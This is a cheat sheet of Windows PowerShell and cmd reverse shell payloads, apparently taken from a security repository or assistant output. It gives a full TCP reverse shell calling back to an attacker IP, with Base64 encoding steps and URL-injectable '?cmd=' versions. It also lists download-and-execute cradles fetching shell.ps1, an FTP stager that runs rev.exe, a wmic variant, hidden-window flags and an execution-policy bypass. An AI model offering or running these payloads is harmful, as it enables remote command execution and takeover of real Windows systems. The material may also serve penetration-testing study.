https://github.com/Kiosec/Shells
```
pwsh
$Text = '$client = New-Object System.Net.Sockets.TCPClient("192.168.45.208",6666);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText =[Convert]::ToBase64String($Bytes)
$EncodedText
exit
```

## 🧠 PowerShell Reverse Shell Payloads – Usage Notes

### 🔍 **1. If you're invoking PowerShell from a command line (e.g. cmd.exe, RCE, scripts):**

- ✅ Use **`-EncodedCommand` with Base64 (UTF-16LE encoded)**.
    
- Example:
    
    cmd
    
    CopyEdit
    
    `powershell.exe -nop -w hidden -EncodedCommand <base64>`
    

---

### 🖥 **2. If you're pasting into a PowerShell prompt (`PS>`):**

- ✅ Use **plaintext PowerShell code**.
    
- Example:
    
    powershell
    
    CopyEdit
    
    `$client = New-Object System.Net.Sockets.TCPClient('10.10.14.2',4444); ...`
    

---

### 🌐 **3. If you're injecting into a web URL, form, or HTTP request:**

- ✅ Use **URL-encoded PowerShell**.
    
- Example:
    
    perl
    
    CopyEdit
    
    `powershell%20-nop%20-w%20hidden%20-c%20%22iex%20(New-Object%20Net.WebClient).DownloadString(...)`
    

---

### 📄 **4. If you're uploading and executing a `.ps1` file:**

- ✅ Use **raw plaintext PowerShell** inside the script.
    
- Execute it with:
    
    cmd
    
    CopyEdit
    
    `powershell -ExecutionPolicy Bypass -File rev.ps1`
    

---

### 💻 **5. If you're using a framework (Metasploit, CS, etc.):**

- ✅ Generate payloads with built-in tools:
    
    bash
    
    CopyEdit
    
    `msfvenom -p windows/x64/powershell_reverse_tcp LHOST=IP LPORT=PORT -f ps1`
    
- ✅ Use delivery methods like `Invoke-WebRequest`, `certutil`, or `bitsadmin`.

### 📌 TL;DR Cheat Sheet

| Context                                  | Use Base64? | Notes                                                     |
| ---------------------------------------- | ----------- | --------------------------------------------------------- |
| PowerShell `-EncodedCommand`             | ✅ Yes       | Must be UTF-16LE encoded                                  |
| Interactive shell (`pwsh`, `powershell`) | ❌ No        | Type or paste the full command directly                   |
| Web injection (SSRF, RFI, etc.)          | ❌ No        | Use **URL-encoded** or raw payloads, depending on context |
| Restricted command injection             | ✅ Maybe     | Use if escaping quotes/chars is hard                      |
| Script file upload (`.ps1`)              | ❌ No        | Just upload raw code                                      |

**Windows reverse shell payloads** you can drop into a `cmd=` parameter (e.g. `?cmd=...`) for RCE on a **Windows target**, like a PHP backdoor, LFI-to-RCE, or SSRF-injected shell.

These are focused on **compactness**, **escaping issues**, and **web-friendly delivery**.

---

## ⚙️ 1. **Base64-Encoded PowerShell (Most Reliable)**

> 🔥 Best for: `?cmd=powershell -enc <Base64>`

**Generate it** on Kali:

```
kali@kali:~$ pwsh
PowerShell 7.1.3
Copyright (c) Microsoft Corporation.

https://aka.ms/powershell
Type 'help' to get help.

PS> $Text = '$client = New-Object System.Net.Sockets.TCPClient("192.168.45.208",6666);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'


PS> $Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)

PS> $EncodedText =[Convert]::ToBase64String($Bytes)

PS> $EncodedText
JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0
...
AYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA


PS> exit
```


---

## ⚙️ 2. **Short PowerShell Reverse Shell (No Base64)**

> 🔥 Best for: Direct shell command injection via `cmd=`

```
`?cmd=powershell -w hidden -c "$sm=New-Object Net.Sockets.TCPClient('192.168.45.208',6666);$st=$sm.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$st.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$s=(iex $d 2>&1 | Out-String );$s2=$s + 'PS ' + (pwd).Path + '> ';$sb=([text.encoding]::ASCII).GetBytes($s2);$st.Write($sb,0,$sb.Length);$st.Flush()};$sm.Close()"`
```

**URL-encode** before injecting.

---

## ⚙️ 3. **Download and Execute Script (Web Delivery)**

> 🔥 Useful if command space is limited


```
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.208/shell.ps1')"
```


Put this as:

`?cmd=powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.208/shell.ps1')`

Then host `shell.ps1` with:

bash

CopyEdit

`python3 -m http.server 80`

---

## ⚙️ 4. **CMD Stager (If PowerShell Blocked)**

> ⚠️ Less stable, but no PowerShell needed

cmd

CopyEdit

`cmd /c echo open 192.168.45.208 6666 > o&echo user 1 1 >> o&echo binary >> o&echo get rev.exe >> o&echo bye >> o&ftp -n -s:o & rev.exe`

Used with:

bash

CopyEdit

`?cmd=cmd+/c+<URL-encoded-version>`

You must host `rev.exe` (like `msfvenom` reverse shell) on an open FTP server or Python FTP.

---

## ⚙️ 5. **WMI Exec Shell (No powershell.exe)**

cmd

CopyEdit

`wmic process call create "cmd.exe /c powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.208/shell.ps1')"`

Useful in **restricted environments** or **command stagers**.